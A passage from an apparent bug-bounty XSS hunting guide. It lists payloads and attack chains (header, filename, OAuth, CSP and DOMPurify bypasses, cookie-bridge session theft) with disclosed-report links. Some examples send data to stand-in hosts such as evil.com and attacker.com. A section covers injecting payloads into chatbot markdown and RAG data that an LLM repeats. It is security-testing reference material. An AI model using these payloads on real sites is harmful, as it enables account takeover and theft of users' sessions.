# evil spec carries an XSS payload in a field the UI renders (e.g. a markdown/description with <img onerror>)
```
Old Swagger-UI versions also DOM-XSS directly via the spec's `url`/OAuth fields. Jamf Pro on `jamfpro.shopifycloud.com` paid **$9,400** ([#1444682](https://hackerone.com/reports/1444682)); GitLab repo API viewer [#1072868](https://hackerone.com/reports/1072868) ($2000); Acronis [#1388788](https://hackerone.com/reports/1388788).

### 3. Content-Type confusion / MIME-sniffing XSS

Turn a non-HTML response into script execution where the body is attacker-controlled:
- **No `nosniff` + sniffable body:** endpoints that echo a request body/param and respond without `X-Content-Type-Options: nosniff` get sniffed to `text/html` by the browser. Send a `.html`-suffixed path or set a filename the server trusts — `echo.urbandictionary.biz` reflected any POST body as HTML when the path ended in `.html` (CSRF→reflected XSS, [#1237321](https://hackerone.com/reports/1237321)).
- **Response-rewrite / HEAD content-type (Safari):** when a proxy/image endpoint takes a `url=` and streams the remote `Content-Type`, host a resource that returns `text/html` (or answer the HEAD with HTML) — Safari sniffs and executes. Bypassed a prior fix on `image.hackerone.live` ([#2106708](https://hackerone.com/reports/2106708)).
- **Upload Content-Type not validated:** upload an `.html`/`.svg` whose `Content-Type` the server trusts, then open it same-origin — stored XSS on the sandbox/CDN origin. `s2.booth.pm` ([#1019425](https://hackerone.com/reports/1019425)); phpBB SVG blocklist + 256-byte scan-limit bypass ([#3606773](https://hackerone.com/reports/3606773)); Roundcube/Nextcloud attachment-display served HTML inline with no CSP ([#3594137](https://hackerone.com/reports/3594137), [#3357808](https://hackerone.com/reports/3357808)).
Detection: after any reflection/upload, check the response `Content-Type` **and** whether `nosniff` is present. Missing nosniff + attacker-influenced body = try sniffing to HTML.

### 4. Reflected XSS via request headers (X-Forwarded-Host, Referer, cookie, UA)

The vulnerable sink is a header value echoed into the page (canonical/`og:`/base URLs, analytics, error pages) — not just a URL param:
- `X-Forwarded-Host: "><script>alert(91234)</script>` reflected into a link/base tag ([#1392935](https://hackerone.com/reports/1392935) $200, [#882220](https://hackerone.com/reports/882220)).
- **Cookie-name / cookie-value reflection:** some pages echo a cookie's *name* or *value* unescaped. Set the cookie on a sibling subdomain (cookie-tossing), then navigate to the vulnerable page so it reflects. Cookie-name reflected on a `.mil` registration page ([#728001](https://hackerone.com/reports/728001)); `hav` cookie reflected → cached → stored XSS → ATO on abritel.fr ([#1760213](https://hackerone.com/reports/1760213)); Yelp smuggled a `guvo` cookie via a query-param cookie-setter to get persistent XSS + ATO ([#2010530](https://hackerone.com/reports/2010530)).
- Referer / User-Agent echoed into dashboards/error pages (also a blind-XSS plant — see OOB section).
Delivery note: header/cookie XSS needs a delivery mechanism — cache poisoning (unkeyed header, see Chain 1), cookie-tossing from a subdomain, or a smuggled request.

### 5. Filename / attachment-metadata attribute breakout

Upload filenames and derived metadata are frequently rendered into an HTML attribute (`src`, `href`, `title`, `alt`) with no escaping — break out of the attribute instead of expecting tag injection:
```
"><img src=x onerror=alert(91234)>.png
"onmouseover="alert(91234)".svg          # breaks out of src="..."
```
WordPress media: an author-controlled sub-size **filename** broke out of the `src` attribute in `get_media_item()` → stored XSS in admin ([#3931771](https://hackerone.com/reports/3931771)); LINE partners filename ([#1639919](https://hackerone.com/reports/1639919) $100); blind XSS via image filename delivered over CSRF to support chat ([#1010466](https://hackerone.com/reports/1010466) $1000); Nextcloud desktop client rendered HTML filenames ([#1668028](https://hackerone.com/reports/1668028) $750). Test: upload with a payload filename, then view every surface that lists the file (library, admin, chat, notification).

### 6. OAuth / OIDC / SSO flow-parameter XSS

Auth flows reflect several attacker-controlled fields into inline script or a `form_post` body — high value because the sink sits on the auth/SSO origin (token scope):
- **`error_description` / `error` into an inline `<script>`:** OAuth handlers interpolate the error string into JS. `'-alert(91234)-'` or `</script><svg onload=...>` breaks out. AI Playground OAuth handler ([#3424998](https://hackerone.com/reports/3424998)); use-mcp `authorizeEndpoint` fed to `window.open` → code exec ([#3211031](https://hackerone.com/reports/3211031) $550).
- **`state` / `redirect_to` in `state`:** Mattermost OAuth-complete endpoints reflected `redirect_to` from `state` ([#1502099](https://hackerone.com/reports/1502099) $150, [#1216203](https://hackerone.com/reports/1216203) $900). World ID OIDC `form_post` response mode wrote an unescaped `state` into the auto-submitting HTML form body ([#2515808](https://hackerone.com/reports/2515808)).
- **`redirect_uri` second-order:** register a client whose `redirect_uri` contains `javascript:`/HTML, then trigger `/authorize` with an active victim session → stored/second-order XSS (MCP Server Portal → ATO [#3316910](https://hackerone.com/reports/3316910)).
- **`logout?service=` / `back_uri` / `dest` / `next_url` / `returnTo`:** logout and post-auth redirect params accept `javascript:` → single-click XSS (Reddit `dest` [#1962645](https://hackerone.com/reports/1962645) $5000, [#1962951](https://hackerone.com/reports/1962951) $500; Larksuite `back_uri` [#955606](https://hackerone.com/reports/955606)).

### 7. AI chatbot / LLM-surface XSS via markdown rendering

Chatbot greetings and LLM responses are rendered as **markdown→HTML** on the client; attacker-controlled text (greeting config, prompt echo, tool output) becomes a markdown image/link that injects HTML:
```
![x](https://x "onerror=...")      ![x](javascript:alert(91234))
[x](javascript:alert(91234))
<img src=x onerror=alert(91234)>   (if raw HTML passes through the renderer)
```
Shopify `help.shopify.com` AI chatbot greeting via markdown image paid **$1,600** ([#2509022](https://hackerone.com/reports/2509022)); generic chatbot [#1735622](https://hackerone.com/reports/1735622); TikTok backend contact-form stored XSS fired in admin tooling ([#3037447](https://hackerone.com/reports/3037447)). Also treat an LLM that renders *indirect* content (RAG doc, tool result) as a stored-XSS sink — plant the payload in the data the model will quote back.

### 8. Open Akamai ARL / edge-config XSS

Akamai-fronted hosts sometimes expose an **open ARL (Akamai Resource Locator)** where the edge reflects a path/query segment into HTML unescaped — exploitable independent of the origin app. Hunt `master-config-*`, `media.*`, and other Akamai edge hostnames; test search-style params (`what`, `where`) and the ARL path for reflection:
```
http://<akamai-edge-host>/.../<script>alert(91234)</script>
?what=<script>alert(91234)>&where=...
```
Evidence: [#1315907](https://hackerone.com/reports/1315907), [#1315898](https://hackerone.com/reports/1315898), [#1305477](https://hackerone.com/reports/1305477), [#1317024](https://hackerone.com/reports/1317024).

### 9. Path-based reflected XSS and error/404 pages

Don't stop at query params — the **URL path segment** and server error pages reflect input too:
- Inject into path segments: `https://target/<script>alert(91234)</script>` or `https://target/foo/"><svg onload=...>` — reflected by routers/breadcrumbs (Reddit path [#1051373](https://hackerone.com/reports/1051373); many `.mil`/gov path-XSS).
- Invalid-path / stack-trace / "page not found" handlers echo the requested path or an exception message — ColdFusion/ASP default error pages, Informatica stack-trace reflection ([#232320](https://hackerone.com/reports/232320)), invalid-path reflection ([#1057419](https://hackerone.com/reports/1057419)).

### 10. HttpOnly-cookie exfil via a same-origin "cookie bridge" (chain amplifier)

HttpOnly blocks `document.cookie`, but many apps expose a same-origin endpoint that *reflects the session cookie back in a response body* (debug/echo/analytics/account endpoints). Once you have XSS on-origin, `fetch()` that endpoint and read the cookie from the body → full ATO despite HttpOnly. Yelp chained XSS + a cookie-bridge endpoint to steal HttpOnly session cookies and take over both business and consumer accounts ([#2089042](https://hackerone.com/reports/2089042)); ESI injection exposed the HttpOnly cookie to a reflected-XSS sink ([#1073780](https://hackerone.com/reports/1073780)). When you confirm XSS, grep the origin for any endpoint that returns the cookie/session in its body before concluding "HttpOnly = no impact."

---

## Techniques From Researcher Blogs

Generalizable primitives distilled from PortSwigger research. (Securitum/Bentkowski mXSS page was unreachable — 302 to a generic index — so mXSS stays attributed to the disclosed-report cases above.)

### Context-specific breakout matrix (encoded `<>` is NOT dead)

Source: https://portswigger.net/web-security/cross-site-scripting/contexts

When `<` / `>` come back encoded, you're in a non-HTML context — identify it from the surrounding bytes and break OUT instead of giving up. Reflect `aaa'aaa"aaa\aaa` plus a backtick and read the exact characters around your canary to pick a row:

- **Inside a tag attribute** (`value="HERE"`): close it and add an auto-firing handler — `" autofocus onfocus=alert(91234) x="`. In an `href`/`src` attr use `javascript:alert(91234)`.
- **`<>` encoded, inside an attribute, quotes filtered server-side:** HTML entities decode *before* JS parsing. In an existing event-handler attribute inject `&apos;-alert(91234)-&apos;` (or `&#39;…&#39;`) — the browser turns `&apos;` into a real `'` and the JS runs; the server-side quote filter never saw a quote.
- **`<>` AND quotes fully blocked, value in an attribute:** add `accesskey="X"` + handler on a tag that survives (anchor/canonical) and trigger via the browser access-key chord — fires on interaction, needs no `<>`/`"`.
- **Inside a JS single/double-quoted string** (`var x='HERE'`): break-run-repair — `'-alert(91234)-'` or `';alert(91234)//`.
- **JS string with quotes escaped as `\'`:** the app prepends a backslash, so send `\\';alert(91234)//` — your first `\` escapes the app's `\`, leaving your `'` live to close the string.
- **JS template literal** (backtick-delimited): don't break the quote — inject `${alert(91234)}`; the substitution evaluates inline.
- **Parentheses filtered:** `onerror=alert;throw 91234` — the handler is `alert`, `throw` hands it the canary, no `()` used.

### CSP bypass via dangling-iframe + window.name capture

See **`hunt-dom`** — the `window.name` / `about:blank` ownership-transfer primitive (read in-page secrets cross-origin under `script-src 'self'` with zero target JS) is owned there. Pairs with the dangling-markup token-exfil note above when script execution is blocked.

---

## Cutting-edge techniques (webhacklist.com corpus)

> Peer-voted top techniques and recent research. Fetch the URL when a technique looks directly applicable to a target.

### DOMPurify Bypasses and Fixes (2024, #5)
- **What:** multiple DOMPurify bypass techniques exploiting mutation XSS, namespace confusion (math/svg), and parsing differentials between the sanitizer and the browser
- **When to use:** target uses DOMPurify for HTML sanitization — check for `DOMPurify.sanitize()` in JS bundles
- **Key insight:** DOMPurify parses HTML in a `<template>` element (inert), but the browser re-parses it in a live context where mutation events can alter the tree post-sanitization; namespace switches between HTML/SVG/MathML create elements that bypass tag allowlists
- URL: https://mizu.re/post/exploring-the-dompurify-library-bypasses-and-fixes

### Bypassing DOMPurify with good old XML (2024)
- **What:** DOMPurify bypass via XML parsing mode — when content is parsed as XML (XHTML, `application/xhtml+xml`), the parser behaves differently than HTML mode
- **When to use:** target serves content as `application/xhtml+xml` or processes XML documents that get sanitized by DOMPurify
- **Key insight:** XML parsing mode treats CDATA sections, processing instructions, and namespace declarations differently — `<![CDATA[<script>alert(1)</script>]]>` passes DOMPurify but executes in an XML context
- URL: https://flatt.tech/research/posts/bypassing-dompurify-with-good-old-xml/

### CVE-2024-4367: Arbitrary JS execution in PDF.js (2024, #7)
- **What:** JavaScript execution via malformed font rendering instructions in PDF.js (used by Firefox, many web PDF viewers)
- **When to use:** target renders PDFs in-browser using PDF.js (Firefox built-in, or embedded pdf.js viewer) — upload a crafted PDF
- **Key insight:** a crafted font glyph description containing JS code gets `eval()`'d during font rendering — no user interaction beyond opening the PDF; works in Firefox's built-in viewer and any site embedding pdf.js
- URL: https://codeanlabs.com/blog/research/cve-2024-4367-arbitrary-js-execution-in-pdf-js/

### Client-Side Path Traversal (CSPT) to CSRF (2024/2025)
- **What:** new attack class — manipulate client-side URL construction to traverse API paths, turning a path traversal in JS `fetch()` calls into cross-site request forgery
- **When to use:** SPA/React/Vue apps where user input flows into `fetch('/api/' + userInput + '/action')` — any relative URL construction in client-side JS
- **Key insight:** inject `../` sequences into a URL path segment to redirect the fetch to a different API endpoint (e.g., `/api/../../admin/delete`); because it's same-origin, cookies/auth headers are attached automatically — CSRF without any token bypass
- URL: https://blog.doyensec.com/2024/07/02/cspt2csrf.html

### Nonce CSP bypass using Disk Cache (2025)
- **What:** bypass `script-src 'nonce-...'` CSP by abusing the browser disk cache — a previously cached script with a valid nonce is replayed from cache even after the nonce rotates
- **When to use:** target uses nonce-based CSP and serves scripts with cache-friendly headers (`Cache-Control: max-age`, no `Vary`)
- **Key insight:** if the page's nonce changes per-request but a previously loaded script is cached with its old nonce, navigating to a page that includes that cached script re-executes it with the cached nonce — the browser doesn't re-validate nonces on cache hits
- URL: https://jorianwoltjer.com/blog/p/research/nonce-csp-bypass-using-disk-cache

### Self-XSS escalation techniques (2025)
- **What:** systematic techniques to escalate Self-XSS (requires victim to paste payload into their own browser) into full reflected/stored XSS impact
- **When to use:** you found a Self-XSS that the program would reject — chain it with login CSRF, clickjacking, drag-and-drop, or OAuth flows to achieve exploitation without victim self-paste
- **Key insight:** login CSRF → log victim into attacker account → Self-XSS fires in victim's browser in attacker's session → redirect back and steal victim's real session; or use clipboard API + social engineering page to get the paste
- URL: https://blog.slonser.info/posts/make-self-xss-great-again/

### CSS exfiltration without network requests (2025)
- **What:** exfiltrate page content via CSS-only side channels that don't trigger network-based CSP/detection — using scroll-based timing, font rendering metrics, and container queries
- **When to use:** you have CSS injection but CSP blocks all JS and external resource loading — `style-src 'unsafe-inline'` only
- **Key insight:** CSS container queries + scroll-snap + `::first-line` pseudo-element create a timing oracle; animated scroll positions leak character-by-character without any `url()` calls or script execution
- URL: https://blog.arkark.dev/2025/09/08/asisctf-quals

### Inline Style Exfiltration with CSS conditionals (2025)
- **What:** steal sensitive data from inline `style=""` attributes using CSS attribute selectors chained with recursive import
- **When to use:** you have CSS injection (via `<style>` or `style=""`) on a page containing CSRF tokens, API keys, or secrets in HTML attributes
- **Key insight:** `input[value^="a"] { background: url(leak?a) }` — enumerate the value character by character; chain with `@import` recursive loading to automate the full extraction in one page load
- URL: https://portswigger.net/research/inline-style-exfiltration

### toString gadget chains for XSS (2025)
- **What:** exploit JavaScript `toString()` implicit coercion to achieve XSS when template engines or frameworks concatenate objects into HTML
- **When to use:** target uses a framework that string-coerces user-controlled objects (Vue.js `{{ }}`, Handlebars, EJS, or any template that calls `.toString()` on input)
- **Key insight:** supply an object with a crafted `toString()` or `valueOf()` that returns `<img onerror=alert(1) src=x>` — the template engine calls `.toString()` during rendering and injects the payload; bypasses sanitizers that check the input type as "not a string"
- URL: https://lab.ctbb.show/research/CVE-2025-59840-unusual-xss-technique-toString-gadget-chains

### DOM Clobbering chaining in the wild (2024)
- **What:** exploit HTML element ID/name attributes to overwrite DOM properties and redirect script/resource loading or bypass security checks
- **When to use:** target page references `window.someConfig`, `document.someElement`, or checks `if (window.globalVar)` — any JS that reads named DOM properties
- **Key insight:** inject `<form id="someConfig"><input name="apiUrl" value="https://evil.com">` — this clobbers `window.someConfig.apiUrl`, redirecting fetch calls to attacker's server; chain with other bugs for full XSS or data theft
- URL: https://buer.haus/2024/02/23/go-go-xss-gadgets-chaining-a-dom-clobbering-exploit-in-the-wild/

### SSO Gadgets: Escalate (Self-)XSS to ATO (2023)
- **What:** abuse SSO redirect chains (OAuth, SAML, OIDC) as XSS amplifiers — a reflected XSS on a low-value SSO subdomain escalates to session theft on the main application
- **When to use:** target uses centralized SSO and you found XSS on any domain in the SSO trust chain
- **Key insight:** SSO login flows pass tokens via redirects; XSS on any domain in the redirect chain lets you intercept the token mid-flow — the SSO system trusts the redirect target, but your XSS steals the auth token before it reaches the legitimate callback
- URL: https://security.lauritz-holtmann.de/post/xss-ato-gadgets/

### Bypassing CSP via URL Parser Confusions (2024)
- **What:** CSP `script-src` allowlist bypass by exploiting URL parsing differences between the CSP engine and the browser's resource loader
- **When to use:** target has a CSP with specific domain allowlist in `script-src` (e.g., `script-src cdn.example.com`)
- **Key insight:** URL parser disagreements on `@`, `\`, `/./`, `/../`, port normalization, and credential syntax between CSP and fetch — `https://cdn.example.com%60attacker.com/evil.js` or `https://cdn.example.com@attacker.com/evil.js` may pass CSP but load from attacker
- URL: https://sudistark.github.io/2024/08/31/bypassing-csp-via-url-parser-confusions-xss-on-netlify-s-image-cdn.html

### Practical client-side path-traversal attacks (2022, #9)
- **What:** foundational research on CSPT — manipulating URL paths in client-side JS to access unintended API endpoints
- **When to use:** any SPA that constructs API URLs from user input (`/api/users/${id}/profile`)
- **Key insight:** `../` in a path parameter traverses the API route tree; because the request is same-origin, it carries full auth — no CORS issues. Combined with a write endpoint, this is CSPT→CSRF
- URL: https://mr-medi.github.io/research/2022/11/04/practical-client-side-path-traversal-attacks.html
